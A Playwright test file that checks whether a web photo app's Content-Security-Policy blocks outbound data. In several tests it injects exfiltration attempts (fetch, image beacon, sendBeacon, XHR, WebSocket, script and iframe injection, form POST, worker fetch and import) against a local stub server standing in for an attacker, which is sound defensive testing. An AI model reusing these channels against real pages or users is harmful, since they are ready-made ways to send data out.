// Privacy, enforced and proven in a real browser (final configuration: the
// Content-Security-Policy in web/index.html is in force for every test here).
//   1. load + sample render + Save PNG + file input: only same-origin GET/HEAD,
//      and no CSP violation by the app itself
//   2. a page-injected cross-origin fetch / <img> / sendBeacon / XHR /
//      WebSocket / <script> / <link> / <iframe> / form submit are BLOCKED: a
//      securitypolicyviolation event for each, and nothing reaches a recording
//      stub server on another local port (= "another origin")
//   3. the same holds INSIDE the real render worker (the worker holds the photo)
//   4. the page works when served from a sub-path (GitHub project pages)
// Run on another engine with E2E_BROWSER=firefox. Serial: one browser at a time.
import { test, expect } from "@playwright/test";
import http from "node:http";
import { startServer } from "./static-server.mjs";
import { launchBrowser, BROWSER_NAME } from "./browser.mjs";
import { grayPNG } from "./image-fixtures.mjs";

test.describe.configure({ mode: "serial" });

const RENDER_WAIT = 90_000;
const PREFIX = "/grain-preview";
let server, prefixed, stub, browser;
let origin, prefixedOrigin, stubOrigin;
const stubHits = [];

function startStub() {
  const s = http.createServer((req, res) => {
    stubHits.push(`${req.method} ${req.url}`);
    // permissive CORS, so a request the CSP failed to stop WOULD be readable
    const js = req.url.split("?")[0].endsWith(".js");
    res.writeHead(200, { "access-control-allow-origin": "*", "content-type": js ? "text/javascript" : "text/plain" });
    res.end(js ? "export default 1;" : "stub");
  });
  return new Promise((resolve) => s.listen(0, "127.0.0.1", () => resolve(s)));
}

test.beforeAll(async () => {
  server = await startServer();
  prefixed = await startServer({ prefix: PREFIX });
  stub = await startStub();
  origin = `http://127.0.0.1:${server.address().port}`;
  prefixedOrigin = `http://127.0.0.1:${prefixed.address().port}`;
  stubOrigin = `http://127.0.0.1:${stub.address().port}`;
  browser = await launchBrowser();
});
test.afterAll(async () => {
  await browser?.close();
  for (const s of [server, prefixed, stub]) await new Promise((r) => s?.close(r));
});

let ctx, page, requests, failed, pageErrors, consoleErrors;

async function open(url, { viewport = { width: 1100, height: 900 } } = {}) {
  ctx = await browser.newContext({ viewport, acceptDownloads: true });
  requests = []; failed = []; pageErrors = []; consoleErrors = [];
  ctx.on("request", (r) => requests.push({ url: r.url(), method: r.method() }));
  ctx.on("requestfailed", (r) => failed.push(r.url()));
  await ctx.addInitScript(() => {
    window.__csp = [];
    document.addEventListener("securitypolicyviolation", (e) =>
      window.__csp.push({ directive: e.effectiveDirective, blocked: e.blockedURI }));
  });
  page = await ctx.newPage();
  page.on("pageerror", (e) => pageErrors.push(String(e)));
  page.on("console", (m) => { if (m.type() === "error") consoleErrors.push(m.text()); });
  await page.goto(url);
  await expect(page.locator("#app")).toHaveAttribute("data-model", "ready", { timeout: 60_000 });
}
test.afterEach(async () => {
  expect(pageErrors).toEqual([]);
  await ctx?.close();
});

async function renderSample() {
  await page.fill("#steps-num", "2");
  await page.dispatchEvent("#steps-num", "change");
  await page.click("#sample-btn");
  const c = page.locator("#picker-canvas");
  await expect(c).toHaveAttribute("data-img-w", "2592", { timeout: 30_000 });
  await page.click('button[data-size="64"]');
  await expect(page.locator("#film-panel")).toHaveAttribute("data-state", "done", { timeout: RENDER_WAIT });
  const px = await page.$eval("#film-canvas", (cv) => {
    const d = cv.getContext("2d").getImageData(0, 0, cv.width, cv.height).data;
    let lo = 255, hi = 0;
    for (let i = 0; i < d.length; i += 4) { lo = Math.min(lo, d[i]); hi = Math.max(hi, d[i]); }
    return { n: cv.width * cv.height, lo, hi };
  });
  expect(px.n).toBe(64 * 64);
  expect(px.hi).toBeGreaterThan(px.lo);
}

const csp = () => page.evaluate(() => window.__csp);

test("1. load + sample render + Save PNG + file input: same-origin GET/HEAD only, no CSP violation", async () => {
  await open(`${origin}/`);
  await renderSample();
  // Save PNG goes through a blob: object URL; the CSP must not break it
  const [dl] = await Promise.all([page.waitForEvent("download"), page.click("#save-png")]);
  expect(dl.suggestedFilename()).toMatch(/^grain-preview-.*\.png$/);
  // the file input still works under the CSP
  await page.setInputFiles("#file-input", { name: "g.png", mimeType: "image/png", buffer: grayPNG(256, 192) });
  await expect(page.locator("#picker-canvas")).toHaveAttribute("data-img-w", "256", { timeout: 30_000 });

  expect(requests.length).toBeGreaterThan(5);
  for (const r of requests) {
    expect(r.url.startsWith(origin + "/") || r.url.startsWith("blob:") || r.url.startsWith("data:"), r.url).toBe(true);
    expect(["GET", "HEAD"], `${r.method} ${r.url}`).toContain(r.method);
  }
  expect(failed).toEqual([]);
  expect(await csp()).toEqual([]);
  expect(consoleErrors).toEqual([]);
  expect(stubHits).toEqual([]);
});

// Everything a page-injected snippet (an XSS, a rogue dependency) could use to
// send data out. Each returns when its attempt has settled.
const ATTEMPTS = {
  fetch: (u) => fetch(u + "/fetch", { method: "POST", body: "x", mode: "cors" }).then(() => "sent", () => "blocked"),
  img: (u) => new Promise((res) => { const i = new Image(); i.onload = () => res("sent"); i.onerror = () => res("blocked"); i.src = u + "/img?d=1"; }),
  beacon: (u) => Promise.resolve(navigator.sendBeacon(u + "/beacon", "x") ? "queued" : "blocked"),
  xhr: (u) => new Promise((res) => { const x = new XMLHttpRequest(); x.onload = () => res("sent"); x.onerror = () => res("blocked"); x.open("POST", u + "/xhr"); x.send("x"); }),
  websocket: (u) => new Promise((res) => { const w = new WebSocket(u.replace("http", "ws") + "/ws"); w.onopen = () => res("sent"); w.onerror = () => res("blocked"); }),
  script: (u) => new Promise((res) => { const s = document.createElement("script"); s.onload = () => res("sent"); s.onerror = () => res("blocked"); s.src = u + "/s.js"; document.head.append(s); }),
  stylesheet: (u) => new Promise((res) => { const l = document.createElement("link"); l.rel = "stylesheet"; l.onload = () => res("sent"); l.onerror = () => res("blocked"); l.href = u + "/s.css"; document.head.append(l); }),
  iframe: (u) => new Promise((res) => { const f = document.createElement("iframe"); f.onload = () => res("sent?"); f.onerror = () => res("blocked"); f.src = u + "/frame"; document.body.append(f); setTimeout(() => res("settled"), 1500); }),
  inlineScript: () => { window.__inlineRan = false; const s = document.createElement("script"); s.textContent = "window.__inlineRan = true"; document.head.append(s); return Promise.resolve(window.__inlineRan ? "ran" : "blocked"); },
};

test("2. injected cross-origin fetch / img / sendBeacon (and more) are blocked by the CSP", async () => {
  await open(`${origin}/`);
  stubHits.length = 0;
  const results = {};
  for (const [name, fn] of Object.entries(ATTEMPTS)) {
    // some engines throw synchronously when the CSP blocks (e.g. new WebSocket in Firefox): also "blocked"
    results[name] = await page.evaluate(`(async () => { try { return await (${fn})(${JSON.stringify(stubOrigin)}); } catch { return "blocked"; } })()`);
  }
  await page.waitForTimeout(500);
  expect(results.fetch).toBe("blocked");
  expect(results.img).toBe("blocked");
  // sendBeacon returns true ("queued") even when the CSP then drops it, so it is judged by
  // its violation event and by the stub below, not by the return value
  expect(results.xhr).toBe("blocked");
  expect(results.websocket).toBe("blocked");
  expect(results.script).toBe("blocked");
  expect(results.stylesheet).toBe("blocked");
  expect(results.inlineScript).toBe("blocked");

  // a securitypolicyviolation event for each of the three required channels
  const v = (await csp()).map((e) => ({ ...e, blocked: e.blocked.replace(/^ws:/, "http:") }));
  const forStub = (dir) => v.filter((e) => e.directive === dir && e.blocked.startsWith(stubOrigin));
  expect(forStub("connect-src").map((e) => e.blocked.slice(stubOrigin.length)).sort(), JSON.stringify(v))
    .toEqual(expect.arrayContaining(["/fetch", "/beacon", "/xhr", "/ws"]));
  expect(forStub("img-src").length).toBeGreaterThan(0);
  expect(forStub("script-src-elem").length + forStub("script-src").length).toBeGreaterThan(0);
  expect(v.some((e) => e.blocked === "inline" && /^script-src/.test(e.directive))).toBe(true);
  // iframe: blocked as well (frame-src falls back to default-src)
  expect(v.some((e) => /^(frame-src|child-src|default-src)$/.test(e.directive) && e.blocked.startsWith(stubOrigin))).toBe(true);

  // and, independent of the browser's reporting: the other origin saw NOTHING
  expect(stubHits).toEqual([]);
  expect(requests.filter((r) => r.url.startsWith(stubOrigin) && !failed.includes(r.url))).toEqual([]);

  // the app is unharmed: it still renders the sample
  await renderSample();
});

test("2b. an injected form POST to another origin is blocked (form-action 'none')", async () => {
  await open(`${origin}/`);
  stubHits.length = 0;
  // Chromium keeps a blocked form navigation "pending" in Playwright's bookkeeping, so this
  // is the last thing this page does; the page is thrown away afterwards.
  await page.evaluate((u) => {
    const f = document.createElement("form"); f.method = "POST"; f.action = u + "/form";
    document.body.append(f); f.requestSubmit();
  }, stubOrigin);
  await expect.poll(async () => (await csp().catch(() => [])).some((e) => e.directive === "form-action"), { timeout: 5000 }).toBe(true);
  expect(page.url()).toBe(`${origin}/`);
  expect(stubHits).toEqual([]);
});

test("3. the real render worker is governed by the CSP too (it holds the photo's pixels)", async () => {
  await open(`${origin}/`);
  await renderSample(); // the worker has been used by now
  stubHits.length = 0;
  const workers = page.workers();
  expect(workers.length).toBeGreaterThan(0);
  // the render worker is started from a blob: bootstrap (that is what makes it inherit the page CSP)
  const w = workers.find((x) => x.url().startsWith("blob:"));
  expect(w, `no blob: worker among ${workers.map((x) => x.url())}`).toBeTruthy();
  const out = await w.evaluate(async ({ u, doImport }) => {
    const r = {};
    try { await fetch(u + "/wfetch", { method: "POST", body: "x" }); r.fetch = "sent"; } catch { r.fetch = "blocked"; }
    try { await new Promise((res, rej) => { const x = new XMLHttpRequest(); x.onload = res; x.onerror = rej; x.open("GET", u + "/wxhr"); x.send(); }); r.xhr = "sent"; } catch { r.xhr = "blocked"; }
    // dynamic import() inside a worker crashes the page when driven through Playwright's Firefox
    // worker.evaluate (a harness limitation), so that probe runs on Chromium only
    if (doImport) { try { await import(u + "/w.js"); r.import = "sent"; } catch { r.import = "blocked"; } }
    return r;
  }, { u: stubOrigin, doImport: BROWSER_NAME === "chromium" });
  expect(out).toEqual({ fetch: "blocked", xhr: "blocked", ...(BROWSER_NAME === "chromium" ? { import: "blocked" } : {}) });
  expect(stubHits).toEqual([]);
  // the worker still works afterwards
  await page.click('button[data-size="128"]');
  await expect(page.locator("#film-panel")).toHaveAttribute("data-state", "done", { timeout: RENDER_WAIT });
});

test("4. served from a sub-path (GitHub project pages): load, worker ready, sample render", async () => {
  await open(`${prefixedOrigin}${PREFIX}/`); // waits for data-model=ready, i.e. the worker answered `ready`
  await renderSample();
  expect(requests.length).toBeGreaterThan(5);
  for (const r of requests) {
    if (r.url.startsWith("blob:") || r.url.startsWith("data:")) continue;
    expect(r.url.startsWith(`${prefixedOrigin}${PREFIX}/`), `outside the prefix: ${r.url}`).toBe(true);
    expect(["GET", "HEAD"]).toContain(r.method);
  }
  const paths = requests.map((r) => r.url.slice(prefixedOrigin.length + PREFIX.length));
  for (const p of ["/app.js", "/worker.js", "/models/stocks.json", "/models/curve.json", "/samples/horses.jpg",
    "/vendor/ort/ort-wasm-simd-threaded.wasm"]) expect(paths, p).toContain(p);
  expect(paths.some((p) => /\/models\/[^/]+\/dit\.onnx$/.test(p))).toBe(true);
  expect(failed).toEqual([]);
  expect(await csp()).toEqual([]);
  expect(consoleErrors).toEqual([]);
});

test("4b. the prefixed server really 404s root-absolute paths (so the test above can fail)", async () => {
  for (const p of ["/app.js", "/models/stocks.json", "/vendor/ort/ort.wasm.min.mjs"]) {
    expect((await fetch(`${prefixedOrigin}${p}`)).status, p).toBe(404);
  }
  expect((await fetch(`${prefixedOrigin}${PREFIX}/app.js`)).status).toBe(200);
  // like GitHub Pages: no trailing slash redirects to the slash form
  const r = await fetch(`${prefixedOrigin}${PREFIX}`, { redirect: "manual" });
  expect([301, 302, 308]).toContain(r.status);
  expect(r.headers.get("location")).toBe(`${PREFIX}/`);
});

test(`(${BROWSER_NAME}) engine note`, () => { /* marks which engine this run used in the report */ });
